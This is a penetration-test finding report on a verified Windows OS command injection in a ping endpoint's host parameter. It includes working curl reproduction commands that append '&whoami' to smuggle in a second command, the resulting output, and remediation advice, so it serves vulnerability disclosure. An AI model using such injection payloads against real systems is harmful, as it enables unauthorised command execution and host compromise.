---
id: FIND-013
title: OS Command Injection in /ping and /api/v2/ping host parameter
severity: critical
cvss: 9.8
category: command-injection
endpoint: GET /ping?host= and GET /api/v2/ping?host=
verification_status: verified
verification_rationale: "Fresh positive reproduction f013_pos_ping.json and f013_pos_v2_ping.json returned stdout 'desktop-i18pngt\\admin' via &whoami; negative control f013_neg_ping.json returned only 'pinging 127.0.0.1'. OS command injection confirmed."
report_status: draft
---

# FIND-013 — OS Command Injection in `/ping` and `/api/v2/ping`

## Summary
The `host` parameter is passed to a shell command. Shell metacharacters
(`&`, `|`, `;`) allow appending arbitrary commands, which execute on the
Windows host and whose output is returned in `stdout`/`stderr`.

## Proof string
`GET /ping?host=127.0.0.1&whoami` →
`{"returncode":0,"stderr":"","stdout":"pinging 127.0.0.1\ndesktop-i18pngt\\admin\n"}`

`GET /api/v2/ping?host=127.0.0.1&whoami` →
`{"returncode":0,"stderr":"","stdout":"pinging 127.0.0.1\ndesktop-i18pngt\\admin\n"}`

## Reproduction
```
curl -s 'http://host.docker.internal:5001/ping?host=127.0.0.1%26whoami'
# → stdout: "pinging 127.0.0.1\ndesktop-i18pngt\\admin\n"

curl -s 'http://host.docker.internal:5001/api/v2/ping?host=127.0.0.1%26whoami'
# → stdout: "pinging 127.0.0.1\ndesktop-i18pngt\\admin\n"
```

## Evidence
- `findings/evidence/13_cmdi_ping_whoami.json`
- `findings/evidence/13_cmdi_v2_ping_whoami.json`

## Impact
Arbitrary command execution as the web application user (`desktop-i18pngt\admin`)
on the server. Full host compromise.

## Remediation
Do not invoke a shell; use an argument-vector API (e.g. `subprocess.run([...],
shell=False)`) with a validated hostname/IP allowlist. The v2 endpoint blocks
`;` and `|` but still allows `&` — block all metacharacters and avoid shell
invocation entirely.

## Uncertainty
Confirmed by direct observation of `whoami` output. Non-destructive payloads
only; no further commands were executed.
